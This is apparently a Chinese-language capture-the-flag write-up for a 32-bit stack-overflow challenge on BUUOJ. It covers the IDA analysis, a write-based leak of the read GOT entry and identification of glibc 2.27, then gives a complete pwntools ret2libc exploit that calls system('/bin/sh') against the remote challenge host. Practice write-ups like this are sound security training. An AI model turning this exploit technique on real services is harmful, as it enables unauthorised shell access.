


- [[#依旧分析IDA|依旧分析IDA]]
- [[#首先就是泄露地址，这个简单|首先就是泄露地址，这个简单]]
- [[#然后本地可以打通，打远程发现又是dumpcore，开始寻找glibc版本|然后本地可以打通，打远程发现又是dumpcore，开始寻找glibc版本]]
- [[#exp：|exp：]]




# 依旧分析IDA

![Pasted image 20260416124540.png](<../pictures/Pasted image 20260416124540.png>)

![Pasted image 20260416124547.png](<../pictures/Pasted image 20260416124547.png>)

- **明显得不能再明显了**

- 这里测试的是溢出0x88，但是发现会break pipe，换成 0x88 + p32(0) 就可以了

---




# 首先就是泄露地址，这个简单

# 然后本地可以打通，打远程发现又是dumpcore，开始寻找glibc版本

- **刚开始寻找的时候用的是read，不行，很多，然后又加了一条 write，定位很明显了，是2.27版本的glibc**

![Snipaste_2026-04-16_12-43-52.png](<../pictures/Snipaste_2026-04-16_12-43-52.png>)





# exp：

```python
from pwn import *
# from LibcSearcher import *

context(arch='i386',os='linux',log_level='debug')
p = process('./a')
p = remote('node5.buuoj.cn', 27022)
elf = ELF('./a')
libc = ELF('libc6-i386_2.27-3ubuntu1_amd64.so')

writes = elf.plt['write']
read_got = elf.got['read']
write_got = elf.got['write']
vul_addr = 0x08048474
payload = b'a' * 0x88 + p32(0)
payload += p32(writes) + p32(vul_addr) + p32(1) + p32(read_got) + p32(4)
p.sendline(payload)

leak = u32(p.recv(4))
print(hex(leak))

libc.address = leak - libc.sym['read']
# libc = LibcSearcher('read', leak)
# libc.select_libc(5)
system = libc.sym['system']
# system = libc.dump('system')
binsh = next(libc.search(b'/bin/sh'))
# binsh = libc.dump('str_bin_sh')

payload = b'a' * 0x88 + p32(0)
payload += p32(system) + p32(0) + p32(binsh)
p.sendline(payload)

p.interactive()
```